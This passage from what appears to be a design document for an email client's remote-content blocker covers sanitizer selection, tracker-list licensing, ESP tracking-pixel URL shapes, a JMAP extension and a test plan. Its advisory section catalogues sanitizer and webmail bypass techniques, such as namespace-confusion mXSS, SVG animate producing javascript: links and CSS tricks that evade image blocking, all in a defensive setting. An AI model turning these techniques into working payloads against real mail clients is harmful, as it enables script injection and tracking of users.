| `svg-hush` | 0.9.7 (2026-08-06) | Apache-2.0 OR MIT | yes, 400 KB | SVG attachments kept as SVG | "removes any elements and attributes that aren't in its allowlist and filters all URLs to be same-origin only"; XML only [V README] |
| `resvg` | 0.50.0 (2026-11-11) | Apache-2.0 OR MIT | not built | Thumbnails of SVG files the user owns; never SVG from mail (`$R/ecosystem.md` §4.22) | Renders without a browser |
| `image` | 0.25.10 (2026-03-10) | MIT OR Apache-2.0 | n/a (server) | Proxy decode and re-encode with `Limits` | |
| `hickory-resolver` / `reqwest` | 0.26.3 / 0.13.5 | MIT OR Apache-2.0 | n/a | Proxy resolver (pinning) and HTTP client | |
| `psl` | 2.1.261 (2026-11-22; a release a day) | MIT/Apache-2.0 | small | Registrable domain in the link gate and domain rules | |
| `linkify` | 0.12.0 (2026-11-21) | MIT OR Apache-2.0 | small | Links in `text/plain` parts (also gated) | |
| `adblock` | 0.13.6 (2026-11-17) | MPL-2.0 | not built | Only if the optional EasyPrivacy download is enabled | Brave's filter-list engine |
| `clearurls` | 0.0.7 (2026-11-01) | LGPL-3.0-only | not built | none | Licence; Kin's own parameter list is enough |
| Dedicated email sanitizers: `mailrs-clean` 1.2.0 (Apache-2.0 OR MIT, 727 downloads), `vespetrel-render` 0.1.0 (13), `html-safe-md` 0.0.1 (97), `sanitize_html` 0.10.0 (MIT, depends on `regex`), `html_sanitizer` 0.1.1 (2018), `bubble-bath` 0.2.1, `htmlsanitizer` 0.2.0 | | | | none | No track record, no advisory history to learn from, several regex-based [V crates.io search results `$T/fetch/search/`] |

**D4 in full.** Kin writes `kin-sanitizer` (about 3-4 kLOC by analogy with ammonia's 5.2 kLOC
`lib.rs` plus 0.5 kLOC `style.rs` [V line counts], minus its configuration surface) on
`html5ever` + `cssparser` + `url`, with a custom arena sink, the typed output of 4.4 and the
classifier of 4.7. Estimated client cost: html5ever + cssparser + url + Kin code, about 650 KB raw
and 220 KB gzip, lazy-loaded (`$R/client.md` budgets "sanitizer lazy at about 215 KB") [A, from 1.6].
The strongest alternative is ammonia with an `attribute_filter` callback (`lib.rs:1383`) recording
URLs; it loses on four measured or verified points: its output is a string, so the browser would
re-parse it; its DOM is behind `cfg(ammonia_unstable)`; it cannot filter `<style>` blocks; and its
URL classification has the two gaps of 1.4. It would be the right choice for a
sanitize-to-HTML-string pipeline; Kin's design has none.

### 5.2 Sanitizer bypass history and what it teaches

**ammonia** (all ten RustSec advisories, verified on rustsec.org pages saved in `$T/fetch/rustsec/`):

| Advisory | Published | Class | Needed configuration | Lesson for Kin |
|---|---|---|---|---|
| RUSTSEC-2019-0001 (CVE-2019-15542, CVSS 7.5) | 2020-10-01 (reported 2019-04-27) | Uncontrolled recursion aborts serialization | none | Depth and node limits |
| RUSTSEC-2021-0074 (CVE-2021-38193) | 2021-07-08 | Namespace confusion (HTML/SVG/MathML) makes an "impossible" DOM that mutates on serialize-parse | a raw-text tag allowed (`title`, `textarea`, `xmp`, `iframe` …) | No round trip; drop `svg`/`math` subtrees |
| RUSTSEC-2022-0003 | 2022-01-19 | `clean_text` missed form feed as whitespace | unquoted attribute templating | Kin's builder never templates strings |
| RUSTSEC-2025-0071 | 2025-09-22 | mXSS after removal of namespace-incompatible tags | `svg` or `math` allowed | Same as 2021-0074 |
| RUSTSEC-2026-0193 (CVE-2026-63430) | 2026-06-30 | `annotation-xml` changes namespace when its `encoding` attribute is stripped | `math` + `annotation-xml` allowed, `encoding` not | Attribute removal can change parsing: another reason not to re-parse |
| RUSTSEC-2026-0213 (CVE-2026-102342) | 2026-07-22 | SVG `set`/`animate` `to`/`values` with `attributeName="href"` produce `javascript:` links | those tags allowed | SMIL indirection is a URL sink |
| RUSTSEC-2021-0157 | issued 2026-10-12 | Quotes in CSS `url("")` not escaped: CSS injection | `style` + `filter_style_properties` | Kin serializes CSS from typed values |
| RUSTSEC-2021-0158 | issued 2026-10-13 | `animateMotion`/`animateTransform`/`animateColor` missed by the SMIL neutralization | those tags allowed | Allowlists beat lists of known-bad |
| RUSTSEC-2026-0373 | 2026-10-17 | `URL("")` matched case-sensitively: URL filtering bypassed with CSS sanitization | `style` + `filter_style_properties` + restricted `url_schemes` | Same class as the gap found here (1.4) |
| RUSTSEC-2026-0533 | 2026-11-13 | MathML text integration points and `foreignObject` holding the other namespace without its root | `math`/`mi` or `svg` partially allowed | Drop whole namespaces |

Six of the ten were issued in 2026. Seven need `svg`, `math`, SVG animation or style filtering
enabled; an eighth (RUSTSEC-2021-0074) is the namespace class that bites through a serialize-parse
round trip even with `svg` and `math` disallowed. Kin's tree has none of these surfaces and its
display path has no round trip.

**DOMPurify** (66 NVD entries mention it; the ones that teach something) [V `$T/fetch/nvd/dompurify.json`]:
CVE-2019-16728 and CVE-2020-26870 (serialize-parse round trips change namespaces; nested `form`
switches to MathML); CVE-2024-45801 and CVE-2024-47875 (nesting depth); CVE-2025-26791 (a template
literal **regular expression** caused mXSS); CVE-2025-15599 and CVE-2026-0540 (the `SAFE_FOR_XML`
**regex** missed raw-text elements `textarea`, `noscript`, `xmp`, `noembed`, `noframes`, `iframe`);
CVE-2026-65914 (sanitized HTML **re-inserted into another parsing context** such as `script`, `xmp`,
`noscript`); CVE-2026-47423 (`selectedcontent` re-clones unsanitized markup); CVE-2026-116802 (the
SMIL `attributeName=href` guard bypassed under `application/xhtml+xml` because names were not
lower-cased); and a 2026 run of `IN_PLACE` failures (CVE-2026-49458, -49459, -49978, -65901,
-65904, -75838, -109344, -109345, -116803: mutating a live DOM with hooks leaves detached or
foreign-realm subtrees armed).

**Webmail, 2020-2026** [V NVD JSON in `$T/fetch/nvd/`; KEV = in CISA's Known Exploited
Vulnerabilities catalogue, with the date added]:

| CVE | Product | Class | Kin corpus vector |
|---|---|---|---|
| CVE-2020-35730 (KEV 2023-06-22) | Roundcube | XSS via link reference in plain-text mail | text-part linkification path (7.7) |
| CVE-2023-5631 (KEV 2023-10-26) | Roundcube | Stored XSS through crafted SVG in HTML mail (`rcube_washtml.php`) | s01-s17 (svg dropped) |
| CVE-2024-42009 (KEV 2025-06-09, CVSS 9.3) | Roundcube | "Desanitization" in `message_body()`: post-sanitization processing reopened XSS | design rule 4 |
| CVE-2024-42010 | Roundcube | `mod_css_styles` lets CSS token sequences through: information disclosure | c01-c41 |
| CVE-2025-68460 | Roundcube | Information disclosure in the HTML style sanitizer | c-group |
| CVE-2025-68461 (KEV 2026-02-20) | Roundcube | XSS via SVG `animate` | s07, s08, s12, s16 |
| CVE-2026-25916 | Roundcube | "Block remote images" does not block SVG `feImage` | s04 |
| CVE-2026-35542 | Roundcube | Remote image blocking bypassed by `body background` | h06 |
| CVE-2026-35543, CVE-2026-35545 | Roundcube | Remote image blocking bypassed by SVG `animate` (`attributeName=fill/filter/stroke`) | s12, s16 |
| CVE-2026-48846 | Roundcube | Remote image blocking bypassed by CSS `var()` | c32 |
| CVE-2026-48848 | Roundcube | CSS injection via SVG `animate attributeName` | s16 |
| CVE-2022-27926 (KEV), CVE-2023-37580 (KEV) | Zimbra | Reflected and stored XSS in the classic client | n/a |
| CVE-2024-27443 (KEV 2025-05-19) | Zimbra | XSS in CalendarInvite header handling | X8 |
| CVE-2025-27915 (KEV 2025-10-07) | Zimbra | Stored XSS from ICS via `<details ontoggle>` | X8 |
| CVE-2024-11182 (KEV 2025-05-19) | MDaemon | XSS in an `img` tag in HTML mail | h38 |
| CVE-2022-29360 | RainLoop | XSS in the email viewer | n/a |
| CVE-2022-3032, CVE-2022-3033, CVE-2022-45414, CVE-2025-3932, CVE-2026-0818, CVE-2026-118174, CVE-2018-5184, CVE-2024-11159 | Thunderbird | Remote-content bypasses (section 2) and remote content in encrypted mail | h17, h32, h12, h19, X14, X19 |
| CVE-2026-26028 | CryptPad | Sanitizer bypass "blocked by our content security policy" | layer (c) as backstop [V via `$R/cryptpad.md`] |

Roundcube alone shipped five remote-image-blocking bypasses in 2026 (feImage, body background,
two SVG animate variants, `var()`), each a construct its filter did not classify as a URL sink.
Every one maps to a vector in Kin's corpus, and in Kin's design each would have been stopped twice:
the tree cannot carry the reference, and the frame's CSP blocks it.

### 5.3 Design rules

1. **Allowlist everything**: elements, attributes per element, CSS properties, CSS functions,
   at-rules, selector features, URL schemes, MIME types. Unknown means dropped (RFC 8621 §9.2: "a
   blacklist approach is likely to result in security issues" [V]).
2. **Parse once**, with a spec-compliant tree builder, and let no other parser see the content on
   the display path: the tree goes to DOM nodes, not to a string.
3. **No regular expressions on markup or CSS.** Regexes are used only on already-parsed URLs for
   tracker matching (DOMPurify CVE-2025-26791, -15599, CVE-2026-0540; MailTrackerBlocker's design).
4. **Never re-parse sanitized output in a different context** (DOMPurify CVE-2026-65914; Roundcube
   CVE-2024-42009). The only HTML serialization is the export path for compose and forward (7.5),
   which is tested for `parse(serialize(t)) == t`.
5. **Make violations unrepresentable**: no URL-bearing variant in the tree, builder tables are
   constants, and a test enumerates them.
6. **Every URL-bearing construct is a URL sink**: `src`, `srcset`, `href`, `xlink:href`,
   `background`, `poster`, `data`, `codebase`, `cite`, `longdesc`, `usemap`, `action`,
   `formaction`, `ping`, `manifest`, SMIL `to`/`from`/`values`/`by` with `attributeName`, CSS
   `url()`, `image-set()`, `cross-fade()`, `image()`, `src()`, `@import`, `@font-face`, and MHTML
   `Content-Location` (ammonia `is_url_attr`, Roundcube 2026).
7. **Drop namespaces you do not need with their subtrees** (`svg`, `math`): this alone removes
   five of ammonia's ten advisories (2025-0071, 2026-0193, 2026-0213, 2021-0158, 2026-0533); typed
   CSS removes two more (2021-0157, 2026-0373) and the absent round trip a third (2021-0074).
8. **Bound everything**: depth 256, nodes 100,000, attributes per element 64, CSS 256 KB, remote
   references 500 per message [A]; above a bound, fall back to the `text/plain` part or the text
   projection.
9. **Fix the parser's semantics explicitly** (scripting disabled, as a mail client) and document it.
10. **Independent defence in depth**: the frame CSP and sandbox are configured as if the sanitizer
    did not exist, and CI keeps running raw-HTML configurations (C3, C4) as browser canaries so an
    engine change shows up (8.4).
11. **Version and re-sanitize**: every cached tree carries the sanitizer and list versions.
12. **Fuzz and diff** (8.2, 8.3).

---

## 6. Tracker intelligence

### 6.1 Open lists, licences and compatibility with Apache-2.0

Sizes counted from the downloaded files; change frequency from each repository's commit feed
(`$T/fetch/atom/`) [V]:

| List | Licence (exact) | Use in an Apache-2.0 project | Size | Change frequency |
|---|---|---|---|---|
| **EasyPrivacy** | "dual licensed under the GNU General Public License version 3 … or (at your option) any later version, and Creative Commons Attribution-ShareAlike 3.0 Unported, or (at your option) any later version" [V easylist.to/pages/licence.html] | Not as Apache-2.0 data. Usable as a separate file under CC BY-SA with attribution; derived subsets stay CC BY-SA. Optional operator download | 56,795 rules (857 exceptions, 41 cosmetic); mostly web trackers | Many commits a day (20 within two hours on 2026-11-22); header `Expires: 4 days` |
| uBlock filters – Privacy | GPL-3.0 [V LICENSE] | Separate download only | 1,799 rules | `Expires: 7 days` |
| AdGuard filters | GPL-3.0 [V] | Separate download only | not counted | n/a |
| **DuckDuckGo Tracker Radar** | CC BY-NC-SA 4.0 [V LICENSE] | **No** (NonCommercial); "not a block list, but a data set" [V README] | not counted | 20 commits 2026-08-26 to 2026-11-11 |
| DuckDuckGo tracker blocklists | CC BY-NC-SA 4.0 [V] | **No** | n/a | n/a |
| DuckDuckGo privacy-configuration (tracking parameters) | Apache-2.0 [V] | **Yes** | 25 parameters (`utm_*`, `gclid`, `fbclid`, `fb_*`, `ga_*`, `mkt_tok`, `hmb_*`, …) | n/a |
| **Disconnect** tracking protection | CC BY-NC-SA 4.0; commercial licences "by email" [V LICENSE, README] | **No** | Has the only general email categories: `Email` 83 entities / 213 domains, `EmailAggressive` 84 / 267 | 20 commits 2026-07-31 to 2026-11-20 |
| **MailTrackerBlocker** | BSD-3-Clause [V] | **Yes**, with the BSD notice | 321 named trackers, 424 patterns | newest 2026-09-12 ("update qualtrics rule"), bulk update 2026-06-27 |
| **Simplify** tracker list | BSD-3-Clause repository licence; the JS file carries MIT-style text with an attribution clause [V] | **Yes**, with notice | about 176 services, about 260 patterns | newest 2022-02-11 |
| **Trocker** | Apache-2.0 [V] | **Yes** | 35 open-tracker vendors (about 138 host strings) plus a click-tracker list | newest 2026-07-10 |
| Ugly Email trackers | **no licence file** (every LICENSE/COPYING variant 404) [V] | **No** (all rights reserved by default) | 58 patterns | newest 2022-05-24 |
| HEY's 2020 tracker module (public gist) | no licence | Reference only | about 51 services + Litmus CSS and GMass blockers + generic small pixel | 2020 |
| Proton | no published list ("link detection list and open-source block lists") [V support page] | n/a | n/a | n/a |
| Thunderbird | no tracker list; blocks all remote content [V source] | n/a | n/a | n/a |
| Firefox query stripping (Remote Settings) | not stated in the data [R: Mozilla data is usually MPL-2.0] | Parameter names are facts; write Kin's own list | 22 parameters (`mc_eid`, `_hsenc`, `__hssc`, `__hstc`, `__hsfp`, `hsctatracking`, `mkt_tok`, `oly_anon_id`, `oly_enc_id`, `vero_id`, `__s`, `gclid`, `dclid`, `msclkid`, `fbclid`, `twclid`, `wbraid`, `gbraid`, `yclid`, `ysclid`, `_openstat`, `wickedid`) | n/a |
| ClearURLs rules | LGPL-3.0 [V] | Separate optional download | 206 providers, 742 rules, 65 redirections | newest 2026-11-21 |
| Brave `clean-urls.json`, `debounce.json` | MPL-2.0 [V] | Yes as separate MPL files (file-level copyleft) | 51 and 48 entries | daily |

**D9.** Kin keeps its own list in the repository (`spec/trackers/*.toml`, Apache-2.0), each entry
`vendor`, `kind` (`open` | `click` | `beacon` | `css`), host suffixes, anchored path patterns,
parameter names, `source` (ESP documentation URL or the BSD/Apache list it came from),
`first_seen`, `last_verified`; a NOTICE file carries the BSD-3-Clause attributions. Releases are
content-addressed; the list version is advertised in the capability object and the list is served
from Kin's own origin as a static asset (clients never fetch it from a third party). Strongest
alternative: EasyPrivacy through `adblock-rust`. It loses: share-alike data, 56,795 web-oriented
rules for a problem where a few hundred email shapes and structural heuristics do the work, and
branded tracking domains defeat host lists anyway (6.2).

### 6.2 Starter set: open-pixel and click-redirect shapes of the large senders

ESPs let customers serve tracking from their own domain ("link branding": "your open tracking image
will be served from your branded domain instead of from SendGrid.net" [V Twilio SendGrid docs via
search]; Amazon SES "custom redirect domain" CNAMEd to `r.<region>.awstrack.me` [V AWS docs]), so
host lists miss branded traffic and **path shapes** carry the load.

| Sender | Open pixel | Click redirect | Source |
|---|---|---|---|
| Amazon SES | 1x1 GIF "which includes a unique file name for each email"; `*.awstrack.me/I0/…` | `https://<custom-domain>/CL0/<percent-encoded destination>/<index>/<messageId>/<hmac>`, `/CL1/<custom-path>/…` (destination embedded, so unwrappable offline) | [V docs.aws.amazon.com/ses/latest/dg/configure-custom-open-click-domains.html; MTB] |
| SendGrid / Twilio | `/wf/open?upn=…` on `sendgrid.net` or a branded host; also `/ss/o/`, `/mpss/o` | `/ls/click?upn=…` | [V SendGrid docs for branding; MTB for paths; R `/ls/click`] |
| Mailgun | `email.<domain>/o/eJ…` (base64 of a zlib stream starts `eJ`) | `email.<domain>/c/…` | [V Mailgun API: `<web_scheme>://<web_prefix>.<domain_name>/…`, prefix default "email"; MTB `/o/eJ`; R `/c/`] |
| Mailchimp (Intuit) | `*.list-manage.com/track/open.php?u=…&id=…&e=…`, `us<N>.mailchimp.com/mctx/opens` | `*.list-manage.com/track/click?u=…&id=…&e=…` | [MTB; HEY gist; R click] |
| HubSpot | `t.hubspotemail…`, `t.sidekickopen*`, `t.signaux*`, `t.senal*`, `t.sigopn*`, `/e2t/o/` | `/e2t/c/`, `/e3t/[bc]to/`, `hubspotlinks.com/[bc]to/` | [MTB] |
| Salesforce Marketing Cloud | `/open.aspx?…`, `pixel.inbox.exacttarget.com/pixel.gif` | `click.<domain>/?qs=…` | [MTB; R click] |
| Klaviyo | `trk.klaviyomail.com`, `ctrk.klclick[123].com/o/` | `ctrk.klclick*.com/…` | [MTB] |
| Brevo (Sendinblue) | `sendibtd.com`, `sendibw.com/track/`, `amxe.net` | | [MTB] |
| Postmark | `pstmrk.it/open…` | `click.pstmrk.it/…` | [MTB; HEY gist; R click] |
| Constant Contact | `rs6.net/on.jsp` | `*.rs6.net/tn.jsp?…` | [MTB; R click] |
| Campaign Monitor | `cmail<NN>.com/t/`, `createsend<N>.com` | | [MTB] |
| Mailjet | `/oo/<id>/<8 chars>/e.gif` | `mjt.lu/lnk/…` | [MTB; R click] |
| Iterable | `/s/eo/<token>/<id>/<NN>` | | [MTB] |
| Customer.io | `track.customer.io/e/o`, `customeriomail.com/e/o` | `/e/c/…` | [MTB; R click] |
| SparkPost | `/q/…~~/` | | [MTB] |
| ActiveCampaign | `/lt.php?…` | `/Prod/link-tracker?nl=` | [MTB] |
| Zoho Campaigns | `/open.gif`, `sender<N>.zohoinsights-crm.com/ocimage/` | `maillist-manage.com/clicks/` | [MTB] |
| Substack | `substack.com/o/` | `substack.com/redirect/…` | [MTB; R click] |
| Personal trackers | Superhuman `r.superhuman.com`; Mailtrack `mailtrack.io/trace`, `mltrk.io/pixel`; Yesware `t.yesware.com`; Mixmax `track.mixmax.com`; Streak `mailfoogae.appspot.com`; Outreach `…/api/mailings/opened`; Litmus `emltrk.com` | | [MTB; HEY gist] |

Each row becomes a corpus entry with a synthetic URL of that shape (8.1), so a regression in the
classifier is a failing test, not a silent miss.

---

## 7. Approval UX and data model

### 7.1 Choices and when each is offered

Banner on a message with blocked content (wording [A]): **"14 images blocked, 3 of them trackers
(SendGrid open pixel, Mailchimp open pixel, a hidden 1x1 image). [Load images once] [Always for
news@shop.example] [Always for shop.example] [Never]"**

| Choice | Effect | Offered when |
|---|---|---|
| Load once | Per-user decision on this message (`remoteContentPolicy: "allowNoTrackers"`); non-tracker resources fetched now through the proxy, stored with the message; never asked again for this message | Always, except in Junk/Phishing, where it needs a second confirmation |
| Always for this sender | `SenderRule { match: "news@shop.example", remoteContent: "allowNoTrackers" }`; future mail from that address is prefetched when it arrives (7.2) | Only if **authOK** for that address (below) |
| Always for this domain | `SenderRule { match: "@shop.example" }` (or `"@*.shop.example"` to include subdomains) | Only if authOK for that domain |
| Never | `SenderRule { remoteContent: "block" }`; banner becomes "Blocked by your rule (change)" | Always |

**authOK(message, identity)** [A, built on `$R/mail.md` D8-D10]: Kin's own `Authentication-Results`
(with Kin's authserv-id; foreign instances are deleted at ingest) shows `dmarc=pass` with
`header.from` equal to the identity's domain (RFC 9989), **or** the domain publishes no DMARC policy
(`dmarc=none`) and a DKIM signature passes whose `d=` is aligned (same organizational domain by the
RFC 9989 tree walk). ARC never substitutes (`$R/mail.md` D6: verify, "never trust by default"; ARC
is headed for Historic). The check runs twice: when offering "always", and every time a rule is
applied. A message that claims a trusted From but fails it renders blocked with "This message says
it is from news@shop.example but that could not be verified, so your rule was not applied."

Precedence, most specific first: organisation lock > per-message decision > address rule > domain
rule > account default. Between equally specific rules (two devices offline), `block` wins.

Organisation controls through Kith (R9), in Kith's action style (`Action::"Type.verb"`, as in
`$R/kith.md`): `Action::"Tenant.manageRemoteContent"` (set and lock the default, publish org rules
such as "allow for our own domains"), `Action::"SenderRule.set"` (users, within the lock),
`Action::"RemoteContent.fetch"` on `Email::"<id>"` (authorizes each proxy call; in a shared mailbox
the decision is per user, as `$R/jmap.md` §9.1 proposes). Internal senders get no implicit trust:
internal newsletters also embed third-party trackers [A].

### 7.2 Where decisions live and how they sync

| Account kind | SenderRule storage | Delivery-time prefetch | Sync and offline |
|---|---|---|---|
| Hosted (server-readable) | Postgres rows | Ingest fetches the non-tracker refs of messages that match an "always" rule and pass authOK, and stores the bytes with the message | JMAP `/changes`, StateChange over SSE or WebSocket (R18, R20) |
| Sealed (default) | Sealed objects, like other sender metadata (E2EE D4) | Two options: (1) default: the client's background sync engine fetches through the proxy when it first syncs the message, decoupled from opening; (2) opt-in per rule `serverReadable: true`: a server-readable ingest-rule copy (E2EE 6.5) lets ingest prefetch, at the cost that the server learns which senders you trust | Rules created offline are queued `SenderRule/set` creates (R16); a uniqueness clash on `match` returns `alreadyExists` + `existingId` (`$R/jmap.md` §9.2) and the client keeps the more restrictive value |

Every change is an ordinary JMAP state change, so history comes with the object-history draft once
adopted (R17); the settings page lists all rules with `lastUsedAt`.

### 7.3 JMAP vendor extension (refines `$R/jmap.md` §9.1-9.2)

Capability URIs follow `$R/jmap.md` §3.4 (a URL on a domain the project owns; placeholder
`kin.example`): **`https://kin.example/ns/jmap/remote-content`** and
**`https://kin.example/ns/jmap/sender-trust`**.

Session capability object for `remote-content`:

```json
{ "maxRefsPerEmail": 500, "trackerListVersion": "sha256:9c1e…", "proxyEnabled": true,
  "deliveryPrefetch": true }
```

Account capability object: `{ "default": "block", "defaultLocked": true, "mayCreateDomainRules": true }`.

Email properties, present only when the capability is in `using`:

```json
"remoteContent": {
  "sanitizer": "kin-sanitizer/1.0.0", "trackerList": "sha256:9c1e…",
  "count": 14, "trackers": 3, "linksCleaned": 5, "isTruncated": false,
  "refs": [
    { "id": "r1", "kind": "image", "url": "https://img.shop.example/hero.jpg", "partId": "2", "tracker": null },
    { "id": "r2", "kind": "image", "url": "https://u1.ct.sendgrid.net/wf/open?upn=…", "partId": "2",
      "tracker": { "vendor": "SendGrid", "reason": "vendor" } },
    { "id": "r3", "kind": "background", "url": "https://t.shop.example/b.gif", "partId": "2",
      "tracker": { "vendor": null, "reason": "pixel" } }
  ],
  "fetched": { "r1": "Bq7f3k2…" }
},
"remoteContentPolicy": "allowNoTrackers",
"authenticatedFrom": { "address": "news@shop.example", "domain": "shop.example", "method": "dmarc" }
```

- `remoteContent` (server-set, immutable apart from `fetched`): computed at ingest for hosted
  accounts as `$R/jmap.md` proposes; for sealed accounts the server returns `null` and the client
  computes the identical structure from the decrypted message with the same crate (the sealed
  summary carries a copy for list views and notifications). `kind` adds `background`, `object`,
  `meta-refresh` to the list in `$R/jmap.md`.
- `remoteContentPolicy` (per user, mutable): `"block" | "allowNoTrackers" | "allow" | null`, as
  `$R/jmap.md` defines. Kin's UI sets only `allowNoTrackers`; `allow` (trackers too) exists for
  API completeness behind an explicit second confirmation.
- `authenticatedFrom` (server-set at ingest): the identity authOK establishes, `method` one of
  `"dmarc"`, `"dkim-aligned"` or `null`. It is the trust anchor for rules, more precise than RFC
  9979's `$istrusted` keyword, which `$R/jmap.md` §9.2 notes means "sender name and address are
  verified with high confidence".
- FilterCondition `hasRemoteContent`, `hasTrackers` (from `$R/jmap.md`).

Method **`RemoteContent/fetch`** (new here; `$R/jmap.md` proposed an HTTP proxy endpoint that only
fetches what the server-side `remoteContent.resources` lists, which a sealed account cannot have;
the ticket is `$R/e2ee.md` D23):

```json
["RemoteContent/fetch", { "accountId": "A1", "emailId": "e8k2…", "refs": ["r1", "r2"],
   "tickets": { "r1": { "url": "https://img.shop.example/hero.jpg", "ticket": "q2Vb…" } } }, "c1"]
→ ["RemoteContent/fetch", { "accountId": "A1",
     "fetched":    { "r1": { "blobId": "Bq7f3k2…", "type": "image/webp", "size": 48211 } },
     "notFetched": { "r2": { "type": "trackerBlocked" } } }, "c1"]
```

`tickets` is sent only by sealed accounts (hosted accounts name refs only). `notFetched` reasons:
`trackerBlocked`, `notApproved` (hosted accounts: the server enforces the policy too),
`invalidTicket`, `deniedAddress`, `tooLarge`, `badType`, `timeout`, `upstreamError`. Bytes come back
through the standard `downloadUrl`.

**Stored form.** `$R/storage.md` reserves `? "remote": { * tstr => any }` in the sealed `doc`
record (DAG-CBOR) with "schema in tracking.md". The schema, written once at ingest (or by the client
for client-sealed mail), immutable like the rest of `doc`:

```cddl
remote = {
  "v": 1,                          ; schema version
  "san": tstr,                     ; sanitizer version, e.g. "kin-sanitizer/1.0.0"
  "list": bstr .size 32,           ; SHA-256 of the tracker-list release used
  "n": uint,                       ; remote references found, before any cap
  ? "trunc": true,                 ; refs capped at maxRefsPerEmail
  "refs": [* ref],
  ? "links": { "n": uint, "cleaned": uint, "unwrapped": uint, "params": [* tstr] },
  * tstr => any                    ; readers ignore and keep unknown keys (storage.md convention)
}
ref = {
  "u": tstr,                       ; absolute URL after WHATWG parsing
  "k": 0..11,                      ; 0 image, 1 background, 2 srcset candidate, 3 stylesheet, 4 font,
                                   ; 5 media, 6 frame, 7 object, 8 form, 9 link hint, 10 meta refresh, 11 other
  "p": tstr,                       ; partId of the HTML part
  ? "t": { ? "v": tstr, "r": reason },   ; tracker verdict: vendor and reason code (4.7)
  ? "tk": bstr .size 16,           ; ingest-minted proxy ticket (e2ee.md D23)
  ? "w": uint, ? "h": uint,        ; declared dimensions, if any
}
reason = "vendor" / "pixel" / "hidden" / "css-pixel" / "recipient" / "token" / "learned" / "diff"
```

Per-user, mutable state (`remoteContentPolicy`, the `fetched` map of ref to blob) is not in `doc`;
it lives with the user's other per-message state (keywords), sealed in sealed accounts.

**SenderRule** (`sender-trust`; the shape of `$R/jmap.md` §9.2 plus four properties):

```text
SenderRule
  id: Id                          server-set
  match: String                   "news@shop.example" | "@shop.example" | "@*.shop.example"; unique per account
  remoteContent: "allowNoTrackers" | "block" | null      ("allow" rejected with invalidProperties on rules)
  prefetch: Boolean               default true; fetch approved content when mail arrives
  serverReadable: Boolean         sealed accounts only; opt-in copy for ingest-time prefetch
  requireAuth: Boolean            immutable, always true; documents that authOK gates the rule
  source: "user" | "org"          server-set; org rules are read-only to users
  screen: "accept" | "reject" | null   (first-contact screening, from jmap.md; out of scope here)
  created: UTCDate                server-set
  lastUsedAt: UTCDate | null      server-set
```

GraphQL (R19) exposes the same types generated from the same definitions; for sealed accounts the
resolvers return `null` for server-computed fields, exactly as JMAP does.

### 7.4 The per-message report

Computed by `kin-sanitizer` as a by-product: count of remote resources by kind; trackers with vendor
and reason code (4.7); links cleaned with the parameter names removed; redirectors unwrapped. The
list view shows a small shield with the tracker count (from the sealed summary, so no body fetch);
the message view shows the banner of 7.1 and a details panel: "SendGrid open pixel (matched
`/wf/open?upn=`)", "hidden 1x1 image (pixel)", "5 links cleaned: utm_source, utm_medium,
utm_campaign, mc_eid". After "Load once": "Images loaded through Kin. The sender may learn when you
opened this message; 3 trackers stayed blocked." For an "always" sender prefetched at delivery: "Loaded
when the message arrived; opening it told the sender nothing."

### 7.5 Replying, forwarding and quoting

The composer (the Tiptap/ProseMirror island the owner approved) never receives the original HTML.
It gets the render tree exported to HTML by Kin's serializer (the only HTML export, tested for
round-trip stability) inside a frame with the same `img-src blob: data:` policy, so quoted remote
content cannot load in the composer (Thunderbird CVE-2022-3033 and CVE-2022-45414 were exactly
that) [V]. In the outgoing message: approved, already-fetched images are attached as `cid:` parts of
a `multipart/related` body, so the recipient is not exposed to the original sender's trackers and
the original sender does not learn of the forward; unapproved references and trackers are dropped;
links keep their cleaned destinations (option: "keep links as received"). Remote images pasted by
the user are a user action: the composer asks "Load pasted images through Kin?" and inlines them.
"Forward as attachment" sends the original bytes unchanged.

### 7.6 Printing

The parent builds a print view from the same render tree in a same-origin, script-less frame with
the frame CSP in a meta element (the `builder_test` shape; printing needs no event listeners, so
WebKit bug 218086 does not matter here [R for Safari's handling of parent-built frame content]), re-minting approved images as parent `blob:` URLs, and prints
that. The mail frame keeps no `allow-modals`. Sender `@media print` rules are dropped (c35), so
printing cannot trigger a fetch.

### 7.7 Links

Anchors in the frame are `href="#kin-l-<n>"`; the parent owns `links[n]`:

1. **Unwrap locally** when the destination is inside the wrapper: Amazon SES `/CL0/<encoded>/…` and
   `/CL1/<path>/<encoded>/…` [V AWS docs], Google `/url?q=`, Microsoft Safe Links `?url=`,
   Proofpoint `urldefense.com/v3/__<url>__;…`, Facebook `l.php?u=`, LinkedIn `/redir/redirect?url=`
   [R formats]. A generic `?url=` rule applies only to hosts on the redirector list.
2. **Strip parameters**: `utm_*` plus the DuckDuckGo (Apache-2.0) and Firefox lists (6.1) and Kin's
   own additions; per-domain exceptions where stripping breaks the link (DuckDuckGo keeps an
   exception list for this [V file]).
3. **Show the true destination** in the gate: registrable domain in bold (`psl`), punycode for
   mixed-script hostnames, a warning when the visible text looks like a URL on a different domain,
   the wrapper's vendor when the destination could not be unwrapped.
4. **Open** with `window.open(dest, "_blank", "noopener,noreferrer")`. Setting: always confirm /
   confirm only when a tracker or mismatch was found (default) / open directly (still cleaned).
5. **"Resolve redirect"** for opaque wrappers is offered, not automatic: the server follows the
   redirect chain through the proxy without the reader's identity, which still tells the tracker
   that the link was clicked; the gate says so.

Links in `text/plain` parts (`linkify` 0.12.0) go through the same gate; Roundcube's KEV-listed
CVE-2020-35730 lived in exactly this plain-text path [V].

### 7.8 Notifications, previews, search

Previews, notification text and search snippets are taken from the render tree's text projection;
no notification ever carries an image or URL from message content; avatars are initials or locally
cached (`$R/client.md` §4). For sealed accounts the notification text is produced on the device from
the sealed summary (`$R/e2ee.md` §6, notifications). The server never unfurls links (X28).

---

## 8. Test plan

### 8.1 Corpus

| Set | Content | Expected result |
|---|---|---|
| A | The 136 vectors of `$T/scripts/corpus.py` | Golden render tree, refs and report per `$T/scripts/expected.py` with the four refinements of 3.1 |
| B | X1-X28 as `.eml` files (calendar, vCard, AMP, external-body, nested rfc822, PGP and S/MIME parts, `Content-Location` bases) | No dereference; refs recorded; text output |
| C | One synthetic URL per row of the starter set (6.2) and per `reason` code (4.7) | Classified with the right vendor and reason |
| D | One regression case per advisory in 5.2 (ammonia, DOMPurify, Roundcube, Zimbra, MDaemon, Thunderbird) | Blocked; no script; no request |
| E | A real-world corpus of at least 1,000 marketing and transactional messages (`$R/product.md` acceptance criterion) | Zero requests before approval; after approval only proxy fetches of non-tracker refs |

Files live in `spec/vectors/remote-content/` next to the normative chapter in `spec/`
(`$R/conventions.md` §normative text lists "remote-content rules" there) [V conventions.md:953].

### 8.2 Sanitizer tests (Rust, no browser)

- Golden tests for set A-D.
